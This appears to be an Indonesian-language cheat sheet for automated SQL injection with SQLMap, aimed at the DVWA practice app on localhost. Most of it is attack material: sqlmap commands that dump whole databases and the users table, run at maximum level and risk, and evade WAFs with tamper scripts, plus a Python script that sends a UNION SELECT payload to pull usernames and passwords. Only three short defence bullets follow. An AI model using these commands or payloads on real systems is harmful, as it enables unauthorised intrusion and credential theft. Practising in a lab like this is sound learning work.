# 🔧 SQLMap Automation

## Apa itu?
Tool otomatis untuk detect & exploit SQL Injection. Tinggal kasih URL, SQLMap kerja sendiri!

## Perintah Dasar

```bash
# Basic scan — detect SQLi
sqlmap -u "http://localhost:8080/vulnerabilities/sqli/?id=1&Submit=Submit" --cookie="PHPSESSID=xxx" -p id

# Dump semua data
sqlmap -u "URL" --dump

# Dump database tertentu
sqlmap -u "URL" -D dvwa --dump

# Dump tabel users
sqlmap -u "URL" -D dvwa -T users --dump

# Cek versi database
sqlmap -u "URL" --banner

# Cek current user DB
sqlmap -u "URL" --current-user

# Level 5 (paling aggressive)
sqlmap -u "URL" --level=5 --risk=3

# Bypass WAF
sqlmap -u "URL" --tamper=space2comment,between
```

## Python Mini SQLMap

```python
import requests, re

URL = "http://localhost:8080/vulnerabilities/sqli/"

def inject(url, payload):
    r = requests.get(url, params={"id": payload, "Submit": "Submit"}, cookies=cookies)
    names = re.findall(r"First name: (.+?)<br", r.text)
    return names

# Dump semua user
inject(URL, "' UNION SELECT user, password FROM users#")
```

## Pertahanan
- ✅ Prepared Statements
- ✅ WAF + Rate Limiting
- ✅ Hapus error message detail
